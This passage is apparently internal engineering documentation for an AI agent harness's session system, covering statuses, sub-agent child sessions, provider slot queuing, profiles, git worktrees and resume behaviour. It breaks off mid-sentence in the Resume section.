# Project sessions

A session (IMM-2009; called a conversation until IMM-2199) is one run of an
agent harness that belongs to a project. The
harness lab that once ran sessions beside it was removed (IMM-2560); the
shared harness code stayed.

Its notable properties:

- **Project volumes, not scratch ones.** The launch is
  `runtime.Spec{ProjectID: <project id>, Scratch: false}`, so the Kubernetes
  driver mounts the project's `project-<id>-files` and `project-<id>-sessions`
  claims (`volumes/volumes.go`).
- **No caps, and no max run.** There is no turn, tool-call or
  provider-error cap, and since IMM-2201 no overall deadline: a session
  runs for as long as its harness is alive (see *Run time and liveness*
  below). There is no idle timeout (IMM-2638, which removed the 15-minute
  one: it stopped the harness while background sub-agents still worked): a
  harness stops only when someone stops it, it exits or fails, the run is
  lost, or the server shuts down. A provider may set a run
  cap per turn, off by default.
- **One SDK session across containers.** Every launch passes the harness
  `HUDDLE_SESSION_ID`, the session id, so a message after the harness
  has stopped can relaunch it on the same session and the agent remembers
  the earlier turns (see *Resume* below).
- **Its own storage.** Rows go to `sessions`, `session_messages` and
  `session_events` (migration `000032` (IMM-2663) renamed them from
  `conversations`, `conversation_messages` and `conversation_events`, with
  every other `conversation_*` table, its `conversation_id` columns (now
  `session_id`, and `parent_session_id`), and their constraints, indexes and
  the owner-row trigger, using `ALTER ... RENAME` only). Queries are in
  `db/query/sessions.sql`. Prompt ids are `conv-<session id>-<n>`. The audit
  kind `conversation_title` and the audit subject text `conversation <id>`
  keep the old word: they are stored data, not schema names.
- **Tool input and output in the events** (IMM-2409). The stored
  `tool_started` event carries `input_json` (the tool's whole input as
  compact JSON) and `input_truncated`; `tool_finished` carries `output` (the
  result as text) and `output_truncated`. The harness redacts its secrets and
  caps each at 16 KiB of UTF-8 bytes (a cut `input_json` is no longer valid
  JSON), and the server scrubs the credential out again before storing. The
  event is a whole `jsonb` row in `session_events`, so a tool call adds
  at most about 32 KiB plus JSON escaping; there is no server-side cap. Both
  fields are absent on events stored before this change and on `DENIED`
  tools (no output), and `GET .../events` and the event stream return them
  as stored. The session page's expanded tool row shows `input_json`
  pretty-printed and `output` as plain text (never markdown or HTML), with a
  note when either was cut.

## The runner

`server/sessionrun.go` (IMM-2106) holds `sessionRunner`, which owns
the sessions in flight on this server, and `sessionRun`, one
session's goroutine. It began as a copy of the lab's run loop,
with the caps removed and the storage swapped. What is not
storage-specific lives in `server/lab.go`, `server/labrun.go` and `server/labenv.go`: `LabLauncher` and
`LabSession`, `labPlan` (built with `LabEnv`), `labScrubber`, `labCounter`
(the summary, stored as `LabRunSummary` JSON) and `labEventKind`. The runner
writes through a small `sessionStore` interface that `*sqlc.Queries`
satisfies. The HTTP handlers are in `server/sessions.go` (below).

## Workflow step sessions in the lists (IMM-3173)

Both the project listing (`GET .../conversations`, `Conversation.workflow_run`) and the Activity listing (`ActivitySession.workflow_run`) say which workflow run a session is a step of: `run_id`, `workflow_name`, `status` (the run's), `step_name` and `seq`. It is one extra read for the page (`ListSessionWorkflowRuns`), made only when the caller is a signed-in person, and filled only for sessions in a project where they hold `WorkflowRuns: Read`; otherwise the field is absent. The UI groups such rows under a line with the workflow name and run status that links to the run. See `docs/workflows.md`.

## Statuses

| status | when |
|---|---|
| `running` | a message's turn is in flight, or a turn the harness started by itself is (IMM-2639: a background sub-agent finished and the main agent picks up its result, with no message behind the turn; it is `running` from that `TurnStarted` to its `TurnCompleted`, then `idle`, and a message accepted meanwhile keeps it running until its own turn is over too), Only the root agent's `TurnStarted` starts one (a sub-agent's does not). A newer root `TurnStarted` replaces the tracked turn, and a second `Hello` from the harness (a reconnect) ends it, so a lost `TurnCompleted` does not leave it running for ever. Remaining limit: a lost `TurnCompleted` with no later root turn and no reconnect leaves the session `running` (nothing times it out since IMM-2638, and compaction is refused meanwhile) until someone stops it, or a message is queued but its turn has a slot (written when a message is accepted between turns, and when a resume starts to send queued messages) |
| `running` + `starting` | not a status: the Activity row's `state` and the session's `starting` flag while a turn is in flight (status `running`) but the harness has not said Hello yet: pod scheduling, image pull, harness start (IMM-2722). The lists show **Starting** instead of Running. Ends at the first Hello, or when the launch fails or the Hello wait runs out (`failed`, `end_reason` `no_hello`, for a first launch). Known on the serving pod only. See `docs/activity.md` |
| `queued` | the run is alive but its next turn waits in its provider's slot line (`concurrency_limit`, IMM-2413). **A session that has not launched its harness yet waits here too, with no pod at all (IMM-2438, the launch queue below)**, or waits for the cluster to have room for its pod. Written only when the wait is real, once per wait (a free slot is granted at once and writes nothing), and `running` is written when the slot is granted; a later turn that waits again goes back to `queued`. Treated as live wherever `running` is: the Activity default filter, the startup sweep (marks it `interrupted` like `running`), the redirect, the stream and the "running on another server" 409 rules. It is not resumable. Nothing queued or running is written once the run is ending, and the writes are generation-fenced like the others, so a final status or a newer launch is never overwritten |
| `idle` | between turns with the harness up; also the final status after a harness ended between turns, a lost harness stopped between turns, the harness ending cleanly between turns, or a server shutdown between turns. Resumable |
| `stopped` | the user or an API caller stopped it (`POST .../stop`), or its run's own context was cancelled, not by a server shutdown (IMM-2156). Stopped always means ended on purpose. Nothing cancels a run's context today but the run itself once it has ended; the rule is there so a future cancel cannot end a session `failed` |
| `interrupted` | the server shut down mid-turn, or the startup sweep found it `running`, or the cluster killed the harness's pod after it said Hello (IMM-3202): the pod was evicted, or its agent container was `OOMKilled` or exited 137 (the kube driver marks these exits with `runtime.ErrInfraKilled`), or the pod was deleted under the harness. The end reason is `infra_killed`, or `out_of_memory` for an OOMKilled exit; a notice says the agent was stopped by the cluster and a message resumes it, and the resume keeps the permission mode as after a restart. Not covered: a node that stops responding (the 2-minute lost timeout fires first, so it ends as `lost`), and a graceful pod delete, which usually exits 143 and counts as a crash. A harness that crashes on its own, a launch that never said Hello, a person's stop and a fatal error keep their outcome, and a single-reply child stays `failed`. Resumable. Never a single-reply session, which ends `failed` instead (IMM-2222) |
| `failed` | the harness crashed (a non-zero exit that is not a cluster kill), stopped responding or its stream ended mid-turn, a cut-off event stream, a failed prompt or launch, or a turn past its provider's run cap: something went wrong. A cancel that comes once it is already failing keeps it failed |

**Dismiss (IMM-2618).** A failed or interrupted session stays in the Sessions list until a person dismisses it: `POST .../sessions/{sessionID}/dismiss` (`AgentMessages: Create`) records one row in `session_dismissals` (migration 000026, table renamed in 000032) and answers the session with `dismissed` true. The status does not change (a failed session is still never resumable). The dismissal holds while `dismissed_at >= sessions.updated_at`, so the next status change ends it. Idempotent; 409 for any other status. `GET /api/v1/activity?dismissed=false|true` filters on it (with a `dismissed` filter the fast open-set queries are not used), and the session read and list carry `dismissed` (absent unless true). The Sessions list only shows a failed or interrupted session updated in the last 24 hours (IMM-2647: it sends `updated_since`, which filters on `updated_at`), and has a Dismiss all that sends this route once per row; there is no bulk route. Opening a failed session read-only needs nothing new: its read and events work as for any ended one; resume of `interrupted` is a 200 no-op and the next message resumes it.

**Stopping (IMM-2263).** There is no `stopping` status: the stored status stays
`running` or `idle` until the final one is written. The live view says it
instead: `view.stopping` on the session's detail, and `state` `stopping` on
the Activity row (`docs/activity.md`), from the moment a stop of a run in flight
is accepted until the run ends. It covers a person's `POST .../stop`, and the
server's own stops of a run: the provider's run cap, a lost harness, a newer
launch superseding it, or a server shutdown. A shutdown between turns does not
show it, since nothing is running. The run records it as `stopping` and
`stoppingSince` on `sessionRun` (`server/sessionrun.go`), set where the
stop is requested (`requestStopLocked`) and where the harness is stopped (the
run goroutine's `stop`), under the run's own mutex; `Stop` holds no lock while it
waits for the run to finish, so a second stop, or a message, during it still
answers 503 "the session is still stopping; try again" only when the
request's own wait runs out. Beyond a person's stop it also shows, in full: every single-reply session, briefly at the end of its turn (it stops itself through `requestStopLocked`); every `fatal()` path (an events error, an unattended-screening failure, a failed prompt) until the harness drains; and a server shutdown. `lost` outranks it in Activity. `LabView.stopping` is always false on a lab run.

A failed turn (`TurnCompleted` with `success` false) does not fail the
session: the message row records it and the session goes idle.

**Single-reply sessions** (IMM-2222). A create with `single_reply`
true stops the session once its first message's turn completes,
success or failure. The run sets this up in `followTurnLocked`
(`server/sessionrun.go`): with the turn's completion queued, it asks
for a stop as `POST .../stop` does (`requestStopLocked`), writes no `idle`,
and the session ends `stopped` with `end_reason` `stopped`. The
`turn_completed` event and the message's completion and reply are stored by
the writer's last flush, which runs before `finish` writes the final
status, so no reader sees `stopped` without the reply; the client's
`WaitForReply` and `Watch` check the message's `completed_at` before the
status, so they return the reply. Between the turn completing and `finish`
writing `stopped`, the live status reads `running`, not `idle`, so a reader
never sees a resumable status on the way to the stop.

A single-reply session never ends `idle` or `interrupted`, the two
statuses that advertise a resume, because nothing can resume it
(`singleReplyEndLocked`). Once its turn has completed it ends `stopped`
however the harness then went, a turn that completes while a shutdown is
already stopping the harness included; a user's stop also ends it
`stopped`. One whose turn never completed ends `failed`, and the caller
retries from its own side: a server shutdown mid-turn or while its harness
launches gives `end_reason` `interrupted`, a harness that stops responding
(while it still waits for a provider slot, or mid-turn) gives `lost`, its
provider's run cap gives `run_cap`, and a harness that dies mid-turn fails it
as for any session. One that only waits for a provider slot waits for
as long as its harness is alive (before IMM-2201 the deadline failed it).
The startup sweep marks a
`running` single-reply row `failed` rather than `interrupted`.

The flag is the `single_reply` column on `sessions` (migration 000020, table renamed in 000032)
and is shown as `single_reply` on the session and on Activity rows
(omitted when false). Once the request is authenticated, its message
checked (the 422s) and the session found (the 404), every message to a
single-reply session is refused with 409 before the server looks at
where or whether it is running, whatever its status and on whichever
server: one queued behind the turn would never be sent, and resuming one
would answer a message nobody asked it to keep. The Activity listing marks
these rows rather than hiding them, since the default `running,queued,idle` filter
already drops them seconds after their reply.

`failed` is final: its harness or stream broke, so it is not resumed. A `stopped`
session is not resumed by a message (409), but a person can reopen it with
`POST .../resume` (IMM-2552), which makes it `idle` again; a single-reply one
never reopens.

## Who sent a message (IMM-2023)

Several people can post into one session, so the agent is told who each message
is from. `dispatch` in `server/sessionrun.go` is the only place that calls
`Session.Prompt`, and every user prompt goes through it: the first message,
follow-ups, a resume's own message, the queued messages a resume resends, and
the idle-resume sweep (`resumeQueued`, which relaunches and sends the queue).
Each is sent as `[From <name>] <text>`. Attachments do not append text, so they
are unaffected.

- **Wire only.** The stored `prompt`, the API, the live view and the UI keep the
  text as the person sent it; the prefix is never stored or shown back. A resume
  resends a queued message from its stored (unprefixed) text, so it is prefixed
  once. The SDK transcript already holds the prefixed text of what was sent, and a
  resume does not replay messages from the server, so nothing is prefixed twice.
- **The name** is the display name in the user directory (`users`, the rows
  `GET /api/v1/users` answers the Sessions list's "Started by" from), else the
  local part of the email. The email itself never goes in. A subject with no
  usable name or email (never signed in, or the read failed) is `unknown user`; a
  failed read still sends the message and is asked again for the next one. Names
  are cleaned (control characters become spaces, `[` and `]` are dropped, at most
  80 runes) so a display name cannot close or forge the prefix.
- **Batched.** Before a turn sends, one `GetUsersBySubject` read resolves every
  sender of the waiting messages; results are cached for the life of the run, so a
  queue drained at once costs one read.
- **Automated senders.** A service token (`created_by` `token:<id>`) is not a
  person and its id means nothing to the agent: it is sent as
  `[From an automated client]`, with no lookup. A message with no `created_by` is
  sent unprefixed. There are no server-made prompts today; if one is added it
  should be sent through `dispatch` with an empty author (unprefixed).
- A runner with no directory (`sessionRunner.names` nil, only in tests)
  sends text as it is; `NewSessionAPI` always wires it.

Only that leading prefix is authoritative: the agent is told so by a fixed line
at the top of its instructions (IMM-2566, `senderPrefixNote`, see
`docs/agent-instructions.md`), so text inside a message that merely looks like a
prefix is read as typed by a user. This closes the gap left when the prefix was
added.

## Who is in a session (IMM-2606)

A session a person starts has participants: the starter (owner) and the people they, or any participant, invite. Participants, invitations, the "mine" scope and `mentions` on a message are in `docs/participants.md`. Writing to a session (a message, an answer, a stop, Auto on) needs the starter, a joined participant or a Project Manager; reading does not. A session a project token started has no participants and keeps the role checks alone.

## Child sessions (IMM-2652)

Part of IMM-2650 (sub-agents in their own pods, `docs/design/subagent-pods.md`): child A, the parent link and the cascade stop. Nothing creates a child through a route yet; the dispatch handler (IMM-2653) will.

**The link.** Migration `000029` adds three columns to `sessions` (then `conversations`; renamed in 000032): `parent_session_id` (the session that started it, a foreign key with `ON DELETE CASCADE`), `parent_tool_call_id` (the parent's tool call that did, nullable) and `depth` (how many parents are above it: 0 for a root, 1 for a child of a root, 2 for its child). A root, every row stored before the migration included, is NULL, NULL and 0. Checks: a parent and a depth above 0 go together, a tool call needs a parent, and a session is not its own parent. The cap on depth, fan-out and the per-project cap are the server's to enforce in IMM-2653, not the schema's. `CreateChildSession` (sqlc) inserts a child: the parent must be a session of the same project (no rows otherwise, nothing stored), and the depth is the parent's plus one, taken in the statement. The session's JSON carries it too (IMM-2899, below), as does the Activity row.

**A child is shown inside its parent (IMM-2899).** A child runs in its own pod, but the owner sees it as a sub-agent of the session that dispatched it, never as a session of its own. The API gives the UI what it needs:

- The session read and the project list carry `parent_session_id` and `parent_tool_call_id` on a child (absent on a root, and `parent_tool_call_id` absent when the starter recorded none). A direct link to a child still resolves, and the UI says "Sub-agent of <parent>" with a link back.
- `GET .../sessions?top_level=true` lists only sessions no parent started, filtered in SQL before the page is cut. The default (false) lists every session, children included, so existing callers see no change; the UI always sends `top_level=true`.
- `summary.sub_agents` is the sub-agents the session's own harness started plus its direct dispatched children (one `CountSessionChildren` query per page). A grandchild counts for its own parent. It is on the read and the list, and a session with no summary yet keeps none.
- The session read lists `dispatched_children` (`id`, `name`, `status`, and `parent_tool_call_id` when recorded), oldest first, direct children only, whether or not the parent is in flight here: a parent that has ended, been stopped or restarted elsewhere has no live view, and this is what keeps its sub-agents reachable now that `top_level` leaves them out of the list. It is on the read only, absent from the list and when there are none. A child in flight here shows its live status.
- While the parent is in flight here its live view (`view.roots[0].children`, on the read and on the session stream's state frames) also holds each dispatched child as an agent: `id` and `session_id` are the child's session id, `parent_tool_call_id` is the dispatch call, `name` is the child's title, and `state` is read from the child's own run when it is in flight here (waiting for a person included), else from its stored status (`running` is WORKING, `queued` STARTING, `failed` and `interrupted` FAILED, anything else STOPPED). The graft is made when the read is built and never stored. The UI opens a child from either: the agent in the view (Agents dialog) or the `dispatch_agent` tool call, matched by `parent_tool_call_id` against the view and, with no live view, against `dispatched_children`. Its tab follows the child session's own event stream through its own controller, not the parent's stream filtered by agent id. A grafted agent has no Dismiss: it is a session of its own, not an agent of the parent's harness.
- The Activity listing is unchanged on the wire. The UI folds a child whose parent is on the same page into the parent row's sub-agents (state and waiting kept), so a child that waits for a person still shows on the dashboard; a child whose parent is not on the page stays a row. The server's row never lists a dispatched child in its own `sub_agents` (they are the live view's, which has no graft), so nothing is counted twice.

**The cascade.** A run's children are the runs in flight on this server whose `parentID` names it (`activeChildrenOf`). Stopping a parent (`requestStop`) asks each live child to stop at once, without waiting for the parent's own harness to go down. When a parent's run ends for any reason (a stop, a delete, its harness ending between turns, a failure, a lost harness), `stopChildren` stops every child still in flight and waits for each, then closes the run to new children, before the parent's final status is written. A child's own run does the same, so a grandchild stops too. Delete (`deleteSession`) no longer stops a running child (IMM-3101): a delete of a parent with a running or queued descendant is refused with 409 (see below, where it used to stop the children first). It waits for the parent's own run, then the foreign key deletes the children's rows. A child that already ended (idle, stopped, failed) is not in flight and is left as it is. A child on another server is not reachable from here, as for any run.

**No child outlives its parent.** `launchSession` refuses a new child (`errParentEnded`) unless its parent is in flight here and has not yet stopped its children for the last time. The check and the registration are one step under the runner's lock, so a launch cannot slip in after the parent's final sweep.

**Delete takes the whole tree (owner decision, IMM-2652).** `DELETE .../sessions/{id}` also deletes every descendant session, to any depth, with its messages, events and attachments (`ON DELETE CASCADE` on `parent_session_id`). Their live runs are stopped first (the cascade above). The 204 answer carries the number removed in the `Huddle-Deleted-Sub-Sessions` header (0 for a session with none), and the bulk delete's `deleted_sub_sessions` sums it. The count is read just before the delete (`CountSessionDescendants`), so a child created in between is deleted but not counted. A session's own read carries the number below it as `sub_sessions` (IMM-2653: `CountSessionDescendants`, absent from the list), and the delete confirmation on Activity says "This also deletes N sub-sessions" when the selected rows hold any, from reading each row's detail after the dialog opens (a failed read adds nothing). **A delete is refused (409, naming the sub-agent) while any descendant is `running` or `queued` (IMM-3101)**: a sub-agent that is still working would be wiped mid-turn by the cascade. The check reads the store (`ListRunningSessionDescendantTitles`), so a run on another server counts, and it comes before anything is stopped, but only to give the answer early: the guard that counts is inside the `DeleteSession` statement itself (`AND NOT EXISTS` over the same recursive descendants, status `running` or `queued`), so a sub-agent that starts running after that read and before the delete is not removed. When the delete removes 0 rows and the parent still exists, the descendants are read again and the 409 names one. The bulk delete skips such a parent the same way and does not stop it. Once the sub-agent has stopped, the delete goes through.

**Ended children are deleted after a retention (IMM-3115).** A busy parent dispatches dozens of sub-agents, and once they end they only fill its agent list. A sweep (`server/sessionchildsweep.go`, started with the session API) deletes every session with a parent that has been `stopped` or `failed` for longer than `HUDDLE_SESSIONS_CHILD_RETENTION` (a Go duration, default `1h`; `0` switches the sweep off). It runs at start and every 5 minutes, lists at most 50 per batch and 20 batches per pass, oldest end first, each batch after the last row the pass saw (`ListExpiredChildSessions`, keyset on `(ended_at, session_id)`, so a batch of held or refused children never hides the later ones), and logs the counts (`sessions: ended sub-agent sessions deleted`: deleted, the sub-sessions that went with them, held, skipped). Each child goes through the same `deleteSession` a person's delete takes (resume mark, harness check, row with its messages, events and attachments, its repository workspace, the sessions below it), except that a run of it here is refused rather than stopped. Never taken: a top-level session, a child that is `idle` (waiting for a message), `interrupted`, `queued` or `running`, and a child with any session below it that is not stopped or failed (`CountUnendedSessionDescendants`), since the cascade would take it, and a child whose result was not delivered to its parent (`session_undelivered_results`, written by `deliverSubagentResult` when its attempts run out or the server stops first: the child's session is then the only copy of the reply; a person's delete still removes it). A child whose harness is still up, or that is busy, is skipped and tried at the next pass. Every replica runs the sweep: a row another replica deleted first reads as gone, and the store's own fences refuse one in flight anywhere. When a child ended is `session_ends` (migration 000114), a table of its own rather than a column of `sessions` (the queries list its columns by name), kept by two triggers on `sessions`: a child created in, or moving into, `stopped` or `failed` gets `now()`; a write that keeps the status keeps it; leaving those statuses drops the row. Triggers, so a pod of the previous release writing a status during a rolling deploy keeps it right; the migration stamps the children already ended with the time it runs, so the first sweep after a rollout gives them one retention of grace rather than deleting them at once. The session read's `dispatched_children` carry `ended_at` from it. The parent keeps its record of the dispatch: its `dispatch_agent` call and result are its own events, and once the child is gone `dispatched_children` and the grafted live view no longer name it, so the call renders without its "Open sub-agent" button. The session read sets `ended_at` only when the child's final status (its live one, when it runs here) is stopped or failed. The phone agent switcher lists the live sub-agents (`interrupted` among them: it is resumable) first, then the five most recently ended, and folds the rest behind "N finished" (`agentSwitcherList.ts`); a folded agent that is showing is listed with the expander open.

**A child that never stops.** A parent waits at most twice the harness stop timeout for each child (`stopChildren`). A child whose run has not finished by then is named in a `child_not_stopped` notice on the parent and in the log, its context is cancelled, and the parent ends without it. For IMM-2653: a parent's dispatch wait must also select on the child's own `stopReq` and ctx.

**Restart.** The startup sweep (`MarkRunningSessionsInterrupted`) fails a running or queued child (`failed`, summary kept, no rollout reason) where it interrupts a root, but only while the child is still `single_reply` (IMM-3101): it is owed to its parent, whose run died with the server, so nothing can resume it (a dispatched child is always `single_reply`; IMM-3108). A child that already ended is untouched.

**The launch queue (IMM-2438).** A session's harness pod is launched only when its turn has its provider's slot, so a session waiting for the provider holds no pod and thousands can be accepted at once and worked through at `concurrency_limit` 1. Design: `docs/design/launch-queue.md`; code: `server/sessionlaunch.go`, `server/providerslots.go`.

- **Order.** `drive` asks for the slot (a launch ticket, `acquireLaunch`) before `launcher.Launch` and holds it through the launch; the first turn then runs on it. Tickets are ordered by `sent_at` of the session's oldest unsent message, wherever they join, behind every waiter that already holds a pod (but after 4 grants to those in a row the oldest ticket goes next, so follow-up turns cannot starve the line), and a dispatched child asks without a ticket (it is served with the pod holders). `promote` ("process next") clears the ticket.
- **Status.** The run stores `queued` while it waits and `running` when granted (a slot granted at once stores nothing), and the Activity panel numbers it in the provider's line. A message sent to it is stored and answered at once and goes with the first turn. A redirect is allowed while it waits (nothing runs yet); a stop or a delete ends it with no pod to stop.
- **No timer.** The wait selects on the slot, a stop, a redirect, the run's context and a newer launch only.
- **Quota.** A launch the namespace's ResourceQuota refuses (`runtime.IsQuotaRefused`: the kube driver's `ErrQuotaExceeded`, or "exceeded quota" in the text) is a wait at the quota gate, not a failure: the status stays `queued` (written once, `running` when the launch succeeds), the run holds no slot, only the first refused launch asks the cluster, the gate opens when a pod of this server ends or after a doubling backoff (1s to 30s), and the waiting runs rejoin their line oldest first. A `launch_waiting` notice is stored, and again every 10 minutes while the wait goes on. A refusal that asks for more than the quota holds at all fails the session at once (`launch_failed`, naming the resource). A session has no bound; a dispatched child gives up after `childQuotaWait` (5 minutes) with the refusal as its error (IMM-2657). The launcher call is bounded by `launchBound` (5 minutes) and a stop cancels it (the session ends `stopped`).
- **Restart.** The sweep interrupts a waiting session like any other, including a single-reply one that is `queued` with a message unsent (it had no pod; one that was `running` still fails, and so does a child). `ListSessionsWithQueuedMessages` lists the single-reply ones too when interrupted (nothing else leaves one interrupted) and orders by the oldest queued message's `sent_at`, so the automatic resumes rebuild the line as it was; a resume that has to wait in line gives its resume slot back at once (`lineC`). A server stopping while a session waits ends it `interrupted` with the message still queued. A waiting single-reply session therefore reads `interrupted`, not `queued`, from the sweep until its resume relaunches it: transient, not final.
- **Limits.** The slot is held while the pod starts, and the pod of a finished single-reply session may still be stopping as the next launches, so a few pods can be alive at limit 1; a waiting run costs about 17 to 26 KB of heap (measured, `TestWaitingSessionsHoldNoPodAndLittleMemory`). The line is per API process.

**The parent yields its provider slot while it waits (IMM-2654).** A parent's turn holds a provider slot until it ends, and a dispatch keeps that turn open, so with `concurrency_limit` 1 the child could never be granted one. The run now has `yieldSlot(ctx)` and `reacquireSlot(ctx)` (`server/providerslots.go`; the run goroutine owns the slot, so both are requests to its loop, the `slotOps` case in `sessionrun.go`). The dispatch handler calls `yieldSlot` before it creates the child and `reacquireSlot` after the child's result is in, whatever the result was, and sends each tool result only when its own `reacquireSlot` returns nil. The rules:

- **Release.** `yieldSlot` gives back the turn's slot if it holds one (granted, granted but not yet noticed, or queued by an earlier re-acquire, whose place in line is given up; a harness-started turn holds none, so nothing is released). Dispatches that overlap (fan-out) share the yield: the slot goes back at the first and is taken again after the last. Every `reacquireSlot` returns only once the slot is held, so with overlapping dispatches they all wait for that one grant. The caller's context is not consulted by either call while the run applies it (the yield count always balances); only the wait for the grant honours it.
- **In line.** `reacquireSlot` joins the back of the provider's queue like any turn that asks, so it never jumps a waiter already there. While it waits the session reads `queued`, and `running` once granted. It blocks until the slot is granted, so the parent's turn cannot go on without one.
- **Messages meanwhile.** A message accepted during the wait is stored and queued but not sent (the pump sends nothing while a yield is open: it would take a new slot for a turn that is already open). It goes when the parent has its slot back.
- **Stop.** A stop during the wait releases nothing, because the run holds no slot, and a stop while queued to re-acquire leaves the line when the run ends. A waiting `reacquireSlot` returns `errLabRunEnded`. A reacquire after the turn ended meanwhile (a cancel) takes no slot and returns `errSlotTurnOver`; one with no `yieldSlot` before it returns `errSlotNotYielded` and changes nothing. A caller whose context ends while queued returns its error, and the queued slot is the turn's own, given back when the turn ends.
- **Known follow-ups.** With the launch queue (IMM-2438, below) the parent's re-acquire and the child's slot request are served ahead of every session waiting to launch a pod, behind waiters that already hold a pod in the order they asked. The slot the parent gives back at the yield goes to the first in line, because the child does not exist yet (the dispatch creates it after the yield), and so does the slot the child gives back when its turn completes, before the parent's re-acquire joins the line; each dispatch therefore lets up to two waiting sessions run first. No deadlock, only that fairness. `yieldSlot` and `reacquireSlot` have no caller until IMM-2653 connects them.

**A profile per child (IMM-2883, IMM-2892).** A `dispatch_agent` call may pass `profile: "<name>"`. The SERVER resolves the name through the project's effective profiles (`docs/profiles.md`: the nearest tier wins, a switched-off profile does not count) to a provider, model, tool list and system prompt; the calling session does not choose them. An unknown or switched-off name is an error result that lists the available names, and so is a request from a session that is itself under a profile; nothing starts. A field the profile leaves NULL takes the dispatch default (the parent's provider and model, the harness's tools and prompt). An explicit `provider` and `model` on the call win over the profile's (as they win over the parent's, IMM-2882), and `model` alone keeps the profile's provider when it has one; either way `createPlan` checks the project's allowance for what actually runs, so a profile from an organization or install tier whose model THIS project does not allow is refused with an error that names the profile and its tier. The server sets `HUDDLE_PROFILE`, `HUDDLE_PROFILE_TOOLS` (unset: default; empty: none) and `HUDDLE_PROFILE_PROMPT` on the child's harness and gives it no `HUDDLE_MCP_SERVERS`. The Claude harness runs it with those tools and prompt, no MCP server (so no `dispatch_agent`: a profile's child is a leaf, the answer to whether a coder or reviewer may dispatch further) and no skills. The values resolved at dispatch are stored with the child (`session_profiles`: name, tier, tools, prompt, migration 000074; the model and provider are on its own row), and a resume reapplies exactly those and does not re-resolve the name, so a later edit, switch-off or deletion does not change an interrupted child. For the six-tool coder case the starting context was measured at about 3.8k tokens of starting context against about 18.7k for a default child (estimates; method and table in `docs/harness-contract.md`). The child's permission mode is still the parent's.

**A git worktree per child (IMM-2656).** The server sets `HUDDLE_WORKTREE_ID` (the child's session id) on a dispatched child's harness. The harness makes `<repo root>/.huddle/worktrees/<id>` on branch `huddle/<id>` at the parent's HEAD and works there. When the workspace is below its repository's root (IMM-2935, for example `/workspace/huddle-go` inside `/workspace`), the worktree is the enclosing repository's and the child starts in the matching subfolder of it, so its commits never land in the parent's checkout. The child shares the directory only when there is no repository, no commit, no git binary or `git worktree add` fails; the harness then sends a `WorktreeReport` with `state` `shared` and the reason in `error` as soon as the stream is up, and the server raises a `worktree_shared` notice on the child. At its end it removes the worktree only if clean, otherwise it sends a `WorktreeReport`, which the server stores as a `worktree_kept` notice on the child and folds into the dispatch result (text or error, plus `branch` and `head` when there are commits). **This handoff works only for a repository under the shared `/workspace` (IMM-3099).** A repository under `/repos` is the session's own volume (IMM-3041) that no other session mounts, so a child's commits there are invisible to its parent; that work hands off through the remote: the child pushes its branch to `origin` and reports the branch and head, and the parent runs `git fetch`. `session.md` carries an "Isolation" section saying so whenever the launch has a repository workspace, and the `dispatch_agent` description repeats the rule. Design and reasoning: `docs/design/subagent-pods.md` section 5b.

**The session's git branch (IMM-2952, part of IMM-2230).** Every session, a root as well as a dispatched child, shows the git branch its workspace is on as `branch` on the session read, the project listing and the Activity listing; absent when it has none or has not reported. The Claude harness reads it with git (`harnesses/claude/src/branch.ts`) at start, on a `WorkspaceChanged` (the new cwd), and after each finished tool call and completed turn, and sends a `BranchReport` only when it differs from the last one that reached a live stream, so a quiet session sends none and a stream that was not up yet is retried at the next check. No branch (not a repository, an unborn branch with no commit yet, a detached HEAD, no git binary) is an empty report, which clears an earlier branch; it is never an error. The server (`server/sessionbranch.go`) scrubs the run's credentials from it, refuses a name with a control character, a Unicode format character (bidi overrides, zero-width) or a line or paragraph separator (empty), cuts it to 255 bytes at a rune boundary, and stores it in `session_branches` (migration 000080), fenced on the run's generation so a superseded run cannot overwrite its successor; a failed write is a logged warning. The reads fetch the branches of the page's ids in one query (`ListSessionBranches`) and only for rows the caller can already read, so it has the row's own permission scoping. A dispatched child reports its own worktree's branch (`huddle/<id>`). It is not an event: a message of its own (`BranchReport`, `FromHarness` field 15) rather than a field of `WorkspaceChanged`, which is an ordered, stored event with a capability flag, and a `git switch` is no workspace change. The PR number and state are IMM-2954.

## Resume

IMM-2010. A message to an `idle` or `interrupted` session that is no
longer in flight on this server relaunches its harness, and the agent picks up
where it left off:

- **Where the session lives.** The Claude Agent SDK writes its transcript to
  `$CLAUDE_CONFIG_DIR/projects/<cwd with each / as ->/<session id>.jsonl`.
  The kube driver mounts the project's sessions claim at `/sessions` and sets
  `CLAUDE_CONFIG_DIR=/sessions` (and `HOME=/sessions/home`), and mounts the
  files claim at `/workspace`, the working directory
  (`harness/runtime/kube/kube.go`). Both are fixed, so every container of a
  project sees the same transcripts under the same key. Verified against the
  installed SDK (0.3.322): it reads `process.env.CLAUDE_CONFIG_DIR`, falling
  back to `~/.claude`, and `getSessionMessages(id, {dir})` finds a transcript
  only under that config dir and for that working directory
  (`harnesses/claude/src/session.test.ts` checks both against the real SDK).
- **Which session.** The runner sets `HUDDLE_SESSION_ID` to the session
  id on every launch (`server/sessionrun.go`). The harness resumes that
  session when its transcript exists (`Options.resume`) and otherwise starts
  it under that id (`Options.sessionId`), so the first container's
  transcript is the one the next container resumes
  (`harnesses/claude/src/session.ts`). No proto change and no new column:
  the session id is the session id.
- **The relaunch.** `SendMessage` claims the row with `ResumeSession`,
  which moves it to `running` only from `idle` or `interrupted`, so of two
  racing requests one wins and the other gets 409. It re-checks the
  session's provider and model as Create does (a deleted provider is
  409; a model the provider or project no longer allows is 422), then
  launches with the stored messages and the last stored event seq
  (`LastSessionEventSeq`). The message is recorded at once, numbered
  after the stored ones, answered with 202 and sent when the new harness
  says Hello. Events continue after the stored seqs. The summary carries the
  stored one forward: counts and times are summed, the stored errors come
  first, and `end_reason` is the latest launch's.
- **A resume that does not reach the agent.** If the relaunch fails, or the
  harness ends before it says Hello, the session goes back to the status
  it had (`idle` or `interrupted`) with the error in its summary, so it can
  be resumed again. The message row stays, with no turn: the agent never saw
  it.
- **One live harness per session** (IMM-2129). Two guards keep a
  second harness off the session's SDK transcript and its rows.
  *The launch generation*: `sessions.generation` starts at 1 and goes
  up with every claim (`ResumeSession`) and every startup sweep to
  `interrupted`. A run keeps the generation it launched under, and every
  write it makes (status, messages, events) is fenced on it, so a run that
  has been superseded, such as an old API's still finishing during a
  rollout, can neither overwrite the newer run's status nor take its event
  seqs. The event insert takes a `FOR SHARE` lock on the row, so a batch
  racing a claim either lands before the claim reads the last seq or is
  refused. A run whose write is refused stops its harness and writes
  nothing more. *The harness check*: after the claim, a resume asks the
  driver for harnesses still running for the session (the Kubernetes
